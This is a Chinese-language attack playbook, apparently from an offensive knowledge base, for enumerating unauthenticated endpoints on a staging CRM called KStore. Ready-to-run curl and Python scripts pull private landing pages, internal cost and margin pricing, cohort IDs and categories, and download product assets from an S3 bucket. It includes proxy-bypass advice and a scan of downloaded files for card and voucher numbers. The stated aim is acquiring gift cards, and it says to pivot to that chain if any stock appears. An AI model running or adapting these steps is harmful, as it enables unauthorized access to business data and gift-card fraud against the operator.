# KStore CRM（stage）三读接口零凭据全量枚举
## landing-pages 列表 / landing-pages/{slug}/products / categories → 完整商业目录 + 内部定价 + S3 附件派生读取

## 一、一句话结论

预发 CRM 后端（`stage-platform-<brand>-crm.<domain>`）上三个读接口都不挂鉴权，组合起来可把整站商业目录一次性拖下来：

| 接口 | 零凭据结果 |
|---|---|
| `GET /v1/stores/{storeSlug}/landing-pages?limit=100` | `200 / 26926B`，39 条活动页，含 5 条 `visibility=PRIVATE`、4 条 `pageType=COHORT_LANDING_PAGE`；每条带 `campaignID`、`cohortIDs`（24 位 Mongo ObjectId）、`variants{VID:qty}`、`isActive` |
| `GET /v1/stores/{storeSlug}/landing-pages/{pageSlug}/products` | 逐页 `200`（最大 `60374B`），明文 `costPrice` / `costMargin` / `kstoreMargin` / `cccCommissionPercentage` / `platformFeePercentage` / `cohortDiscounts{discountPercentage}` / `stock` / `denomination` / `userPurchaseLimits` |
| `GET /v1/stores/{storeSlug}/categories` | `200`，完整品类树，含商品引用的内部 `CAT-*` 标识 |

聚合口径：39 个活动页 → 103 条商品条目 → **23 个 distinct product（DIGITAL 17 / PHYSICAL 6）/ 40 个 distinct variant**；
其中 35 页 `/products` 返回 200、4 个 COHORT 页正确 403、1 页 500（variants 为空）。

同时，从商品响应 `attachments` / `imageURL` 提取的 33 个 URL 指向
`stage-platform-<env>-public.s3.<region>.amazonaws.com`，**对已知 key 匿名 200**
（`image/png|jpeg|webp`，0.3~2.7MB，单条最大 2682557B）。
同一 key 改走 `storage.googleapis.com/<bucket>/...` → `404 / 133B application/xml`
⇒ GCS 只是前端 URL 模板常量，真实落盘在 S3。

**负面收口（同样重要）**：全量枚举后 40 个变体 `stock` 全为 `0`，售价最小 1.05 / 最大 91250.976、无一 ≤0，
附件文字层无券码/卡号/订单号命中 ⇒ 该环境**不存在任何可售库存或交付凭证**。
本条只能作为资产情报/枚举面，**不能**作为获卡通道。

## 二、与同族条目的关系（先看这里，别重复造轮子）

- **kb#1030**：stage `landing-pages` 的 `pageType=LANDING_PAGE` 分支缺 cohort/visibility 校验（单页详情 + `/products`）。
  本条是**全量枚举口径**（39 页逐页聚合）并补了 `/categories` 与 S3 附件派生。
- **kb#1065**：stage `products-by-slug` 单商品直取 + 跨店定价。
  本条独立验证了**同一批商品在公开目录 `/products` 恒为空集**，两条互为佐证、可交叉引用。
- **kb#989**：prod 主机列表侧 PRIVATE 元数据泄露（详情 403）。本条为 stage，详情与商品层均 200。
- **kb#1070**：prod `prod-image-bucket.<domain>`「禁列举但放开 GetObject」。
  本条命中**另一个桶** `stage-platform-exlr8-public.s3.ap-south-1.amazonaws.com`（部署前缀与桶策略均不同：
  本桶 ListBucket 亦 403 不可列举，但已知 key 全部 200）。
- 判据差异：1030/1065 证明「某对象越权可读」，本条证明「整站目录可被一次性全量枚举 + 附件可派生」，
  并给出「无可售 SKU」的证伪基线，避免后续把情报面误报成获卡链。

## 三、前置条件

1. 零账号、零 Cookie、零 Authorization / Bearer / token。
2. 仅需请求头 `storeId: <store-slug>`（前端公共租户头；实测不参与鉴权，带与不带内容相同）。
3. `{storeSlug}` 必须是真实存在的 slug（数字 storeId 会 404）。
4. **必须绕本机代理直连**：`curl --noproxy '*'`；python 用 `requests(trust_env=False)` 或
   `urllib.request.build_opener(ProxyHandler({}))`。走代理会静默改写响应，是本类目标最常见的假阴性来源。
5. 环境判定：本形态在**预发（stage）**主机成立；prod 同路径是另一套实现（`products-by-slug` 404/110）。
   打之前先确认主机环境。
6. 附件派生只发 `GET`；**不要** PUT / DELETE / 改 ACL / 改桶策略。

## 四、复现步骤（真实请求 / 真实回显）

```bash
B=https://stage-platform-<brand>-crm.<domain>     # 预发 CRM 后端
S=<store-slug>                                    # 如 kstore-global
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -m 30 -A "$UA")
```

### 步骤 0 —— 基线：确认 `/v1` 存在全局鉴权兜底（排除「全站无鉴权」）

```bash
curl "${C[@]}" "$B/v1/zz-rand-$RANDOM"    # 期望 401 / 103B
# {"error":"unauthenticated","errCode":"UNAUTHORIZED","requestId":"..."}
curl "${C[@]}" "$B/zz-rand-$RANDOM"       # 期望 404 / 19B "404 page not found"
```

### 步骤 1 —— 活动页全量枚举（主判据 A）

```http
GET /v1/stores/{storeSlug}/landing-pages?limit=100 HTTP/2
Host: <crm-backend-host>
storeId: <store-slug>
```

```bash
curl "${C[@]}" -H "storeId: $S" "$B/v1/stores/$S/landing-pages?limit=100" -o lp.json \
  -w '%{http_code} %{size_download}\n'
# 期望 200 / 26926B

python3 - <<'PY'
import json, collections
d = json.load(open('lp.json'))
pages = d.get('storeLandingPages') or d.get('landingPages') or []
print('total', len(pages), 'pagination', d.get('paginationInfo'))
print('visibility', collections.Counter(p.get('visibility') for p in pages))
print('pageType', collections.Counter(p.get('pageType') for p in pages))
for p in pages:
    if p.get('visibility') != 'PUBLIC':
        print({k: p.get(k) for k in ('slug','visibility','pageType','cohortIDs','campaignID','variants','isActive')})
PY
# 实测：total 39，paginationInfo.hasMore=false
#       visibility Counter({'PUBLIC': 26, 'PRIVATE': 5})
#       pageType Counter({'REFERRAL': 18, 'COHORT_LANDING_PAGE': 4, ...})
#       每条含 campaignID、cohortIDs（24 位 ObjectId）、variants{VID:qty}
```

过滤交叉验证（必须做，确认没有「第四类页」被默认过滤掉）：

```bash
curl "${C[@]}" -H "storeId: $S" "$B/v1/stores/$S/landing-pages?limit=100&visibility=PRIVATE" | head -c 200
# 期望与全量内 PRIVATE 计数一致（5）
curl "${C[@]}" -H "storeId: $S" "$B/v1/stores/$S/landing-pages?limit=100&pageType=COHORT_LANDING_PAGE" | head -c 200
# 期望 4
```

### 步骤 2 —— 逐页取商品与内部定价（主判据 B）

```bash
mkdir -p lp_products
python3 - <<'PY'
import json, os, subprocess
B, S = "https://stage-platform-<brand>-crm.<domain>", "<store-slug>"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
pages = json.load(open('lp.json'))['storeLandingPages']
for p in pages:
    slug = p['slug']
    r = subprocess.run(['curl','--noproxy','*','-sS','-m','30','-A',UA,
        '-H', f'storeId: {S}', '-o', f'lp_products/{slug}.json',
        '-w', '%{http_code} %{size_download}',
        f'{B}/v1/stores/{S}/landing-pages/{slug}/products'], capture_output=True, text=True)
    print(slug, r.stdout)
PY
# 实测：35 × 200（最大 multiple-variant 60374B）
#       4 × 403/123B（COHORT 页：{"error":"access denied: this page is restricted","errCode":"FORBIDDEN"}）
#       1 × 500/233B（variants 为空）
```

聚合去重（得到真实商品/变体总量，别拿 103 条原始条目当商品数）：

```bash
python3 - <<'PY'
import json, glob, collections
prods, variants = {}, {}
for f in glob.glob('lp_products/*.json'):
    try: a = json.load(open(f))
    except Exception: continue
    if isinstance(a, dict): a = a.get('products') or []
    for p in a if isinstance(a, list) else []:
        prods[p.get('productID')] = p.get('slug')
        for v in p.get('variants') or []:
            variants[v.get('variantID')] = v
print('distinct products', len(prods), 'distinct variants', len(variants))
print('stock', collections.Counter(str(v.get('stock')) for v in variants.values()))
print('sellingPrice', min((v.get('sellingPrice') or 0) for v in variants.values()),
      max((v.get('sellingPrice') or 0) for v in variants.values()))
PY
# 实测：distinct products 23 / distinct variants 40 / stock Counter({'0': 40}) / 售价 1.05 ~ 91250.976
```

单条明文样本（字段名按回显规范化）：

```json
{"slug":"<product>","productID":"PROD-ef9cb59e-d391-450c","type":"DIGITAL","currency":"USD",
 "variants":[{"variantID":"VAR-19313d82-4428-4796",
   "costPrice":1.05,"costMargin":0,"kstoreMargin":-0.0053,
   "cccCommissionPercentage":0.5,"cccCommissionAmount":0.0053,
   "platformFeePercentage":0,"mrp":1.05,"sellingPrice":1.05,"stock":0,
   "denomination":{"amount":100,"currency":"SGD"}}]}
```

定向折扣/限额样本（另一商品）额外暴露：

```
"userPurchaseLimits":[{"limitType":"COUNT","maxLimit":10,"timeWindow":"WEEKLY"},
                      {"currency":"USD","limitType":"VALUE","maxLimit":1000,"timeWindow":"WEEKLY"}]
"brandConsentConfig":{"consentText":"...","requiresConsent":true}
"cohortDiscounts":{"cohortIDs":["69eb27894bfb93f590249ec3"],"discountPercentage":2}
```

### 步骤 3 —— 公开目录对照（本条关键：证明商品不可从目录寻址）

```bash
curl "${C[@]}" "$B/v1/stores/$S/products?limit=100"
# 期望 200 / 62B
# {"pagination":{"hasMore":false,"nextCursor":""},"products":[]}
for q in 'status=ACTIVE' 'includeInactive=true' 'page=0' 'offset=0' 'pageNo=1' 'type=DIGITAL' 'limit=100'; do
  printf '%-22s ' "$q"
  curl "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' "$B/v1/stores/$S/products?$q"
done
# 8 种参数形态全部 200/62B 空集 ⇒ 23 个商品完全无法从公开目录寻址，
# 只能经 landing-pages/{slug}/products 或 products-by-slug 取值（绕过「未发布商品不可见」约束）
```

### 步骤 4 —— 品类树（零鉴权，作未公开商品的聚合入口）

```bash
curl "${C[@]}" "$B/v1/stores/$S/categories" -o cats.json -w '%{http_code} %{size_download}\n'
# 期望 200，完整品类树，含商品引用的内部 CAT-* 标识（如 CAT-9dea0708-cde4-42c1）
# ?includeInactive=true / ?status=ALL / ?limit=200 各形态均 200
```

### 步骤 5 —— 附件派生 → S3 对象匿名读（主判据 C）

```bash
# 从商品响应提取附件 URL（attachments / imageURL，可能带 % 编码）
python3 - <<'PY'
import json, glob, re
urls = set()
for f in glob.glob('lp_products/*.json'):
    txt = open(f, encoding='utf-8', errors='ignore').read()
    urls |= set(re.findall(r'https://[^"\']+?\.(?:png|jpe?g|webp)', txt))
print('urls', len(urls))
open('att_urls.txt','w').write('\n'.join(sorted(urls)))
PY
# 实测提取 33 个

while read -r u; do
  curl --noproxy '*' -sS -m 40 -A "$UA" -o /dev/null -w "%{http_code} %{size_download} %{content_type}  $u\n" "$u"
done < att_urls.txt
# 实测：33/33 全部 200；image/png|jpeg|webp；0.3~2.7MB
# 例：https://stage-platform-<env>-public.s3.<region>.amazonaws.com/assets/store/products/<file>.png
#     → 200 / 2090075B / image/png
```

关键对照（区分 CDN 缓存与真实对象 / 区分前端模板与真实存储）：

```bash
# 同一 key 改走 GCS 前缀 → 404 / 133B application/xml
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' \
  "https://storage.googleapis.com/<bucket>/assets/store/products/<file>.png"
# 桶列举仍被拒 → 403（无法自枚举，只能按已知 key 读）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://stage-platform-<env>-public.s3.<region>.amazonaws.com/?list-type=2&max-keys=5"
# 带随机 cache-buster 复打一次，仍 200 才算源站对象级匿名可读
```

### 步骤 6 —— 负面收口（必做，防止把情报面误报成获卡通道）

```bash
# a) 可售性聚合：stock 分布 / 售价下界
python3 - <<'PY'
import json, glob, collections
vs = {}
for f in glob.glob('lp_products/*.json'):
    try: a = json.load(open(f))
    except Exception: continue
    if isinstance(a, dict): a = a.get('products') or []
    for p in a if isinstance(a, list) else []:
        for v in p.get('variants') or []: vs[v.get('variantID')] = v
print('stock =', collections.Counter(str(v.get('stock')) for v in vs.values()))
print('stock>0 =', sum(1 for v in vs.values() if (v.get('stock') or 0) > 0))
print('selling<=0 =', sum(1 for v in vs.values() if (v.get('sellingPrice') or 0) <= 0))
print('denom<=1 =', sum(1 for v in vs.values()
      if ((v.get('denomination') or {}).get('amount') or 99) <= 1))
PY

# b) 券码/卡号/订单号正则：对落盘附件逐个 strings 后扫（不要直接 grep 二进制 PNG）
for f in att_files/*; do
  strings -n 4 "$f" | grep -Eo '([0-9]{4}-){3}[0-9]{4}|[0-9]{12,19}|ORD-[A-Za-z0-9-]+|CMP-[A-Za-z0-9-]+|/redeem/|/voucher/' && echo "HIT $f"
done
# 实测：文字层零命中；仅 2 个 PNG 出现纯像素噪声误报（strings 复核为图像数据）
```

## 五、判据表

| 观测 | 含义 |
|---|---|
| `/v1/zz-rand` → `401 / 103B unauthenticated` | 主机存在全局鉴权中间件，200 不是「全站放开」 |
| landing-pages 列表零凭据 `200 / 26926B`、`hasMore=false`、39 条 | 活动页枚举面完全匿名；数量已列尽 |
| 列表内同时出现 `visibility:"PRIVATE"` 与 `cohortIDs` | 服务端自认该对象受限，却仍下发给匿名调用者 |
| `/landing-pages/{slug}/products` 零凭据 `200` 且含 `costPrice`/`kstoreMargin`/`cohortDiscounts` | 商品层同样漏挂鉴权，内部定价明文 |
| 同批 `pageType=COHORT_LANDING_PAGE` 的 4 页 `403/123B` | 拦截机制存在，缺陷定位到具体分支而非全站放开 |
| `/v1/stores/{s}/products?limit=100` → `200 / 62B products:[]`，8 种参数同空 | 上述商品在公开目录不可寻址，本枚举绕过了「未发布商品不可见」 |
| `/categories` 零凭据 200 且含 `CAT-*` | 品类维度同样无鉴权，可作反查聚合入口 |
| 附件 33/33 `200 image/*`，同 key 走 GCS → `404/133B` | 真实存储为 S3 且对象级匿名可读；GCS 仅为前端模板常量 |
| 桶 `?list-type=2` → `403` | 桶不可列举，key 必须从业务响应派生 |
| `stock` 全 `0`、无 ≤0 售价、附件无券码正则命中 | 无任何可售变体 / 无交付凭证 → **获卡链路负面收口** |

## 六、影响与边界（别夸大）

已证实：

- 零凭据一次性枚举**全部 39 个活动页**（含 5 条 PRIVATE、4 条 COHORT 页）的 `campaignID`、
  内部 cohort ObjectId、`variants{VID:qty}` 与上下架状态；
- 逐页取回 **23 个商品 / 40 个变体**的完整内部定价：`costPrice`、`costMargin`、`kstoreMargin`（可为负）、
  `cccCommissionPercentage` / `cccCommissionAmount`、`platformFeePercentage`、`mrp` / `sellingPrice`、
  `stock`、`denomination`、`userPurchaseLimits`、`brandConsentConfig`、`cohortDiscounts{discountPercentage}`；
- `/categories` 完整品类树与内部 `CAT-*` 标识；
- 商品附件从公开 S3 桶按已知 key 匿名下载（33/33），可做图片指纹/素材取证；
- 上述商品在公开目录恒为空集，枚举面绕过了「未发布商品不可见」的业务约束。

未证实（不要写进报告）：

- **无法下单或兑换**：40 个变体 `stock` 全为 `0`，无一可售；
- 未取得券码 / 卡号 / 礼品卡 PIN / 订单号 / 任何 session；
- `cohortID` 能否被客户端用于伪造 cohort 归属、领取定向折扣价 —— 未验证；
- 桶不可列举，无券码/订单语义前缀证据（不要按「桶泄露卡密」定级）。

⇒ 定级 **medium**。真实价值是「三接口路由级鉴权缺失 + 完整商业目录/成本基线/cohort 体系情报 + 公开附件桶」，
对获卡任务是**选品与定价情报**，不是终局通道。

## 七、失败时的常见原因

1. **走了本机代理** → 响应被改写或命中缓存，出现体积/字段对不上。必须 `--noproxy '*'`。
2. **只打 prod** → prod 是另一套实现（`products-by-slug` 404/110、landing-pages 行为不同），先确认环境。
3. **只测列表就收工** → 漏掉商品层与附件派生；反之只测商品 403 就判「无漏洞」→ 漏掉列表侧（kb#989 形态）。
4. **`storeId` 传数字 id / 打前端域名** → 404 或 Next.js SPA 兜底 200 HTML，看不到 JSON。
5. **响应中 `visibility` 字段消失，或 PRIVATE 条目在商品层转为 403** → 厂商已修，本条不成立。
6. **把 103 条商品条目当商品数** → 必须按 `productID` / `variantID` 去重，否则商品/变体数量虚高。
7. **把公开 S3 桶当可列举桶** → ListBucket 是 403；只能按业务响应派生的已知 key 读。
8. **PNG 二进制直接 grep 出「卡号」** → 像素噪声误报，必须 `strings`/`file` 复核。
9. **TLS `unexpected eof while reading`** → 本机出口与边缘抖动，重试即 200，不作判据。

## 八、证伪条件

- 任一 `/landing-pages/{slug}/products` 或 `products-by-slug` 的 variant 出现 `stock>0`
  → 「无可售卡」结论推翻，需立即转获卡链路验证；
- 出现 `sellingPrice<=0` 或 `denomination.amount<=1` 的 `isActive` 变体
  → 「无低价下单候选」推翻；
- landing-pages 列表出现 `hasMore=true` 或超过 39 条 → 本次 seed 不完整，需补枚举；
- 任一附件对象内容出现真实 4-4-4-4 / 15~19 位卡号 / ORD- 订单号 → 影响面升级；
- `/v1/stores` 下任一新资源面返回非 `404/19` 且非 `401/103` → 存在第六个匿名注册面，需重估。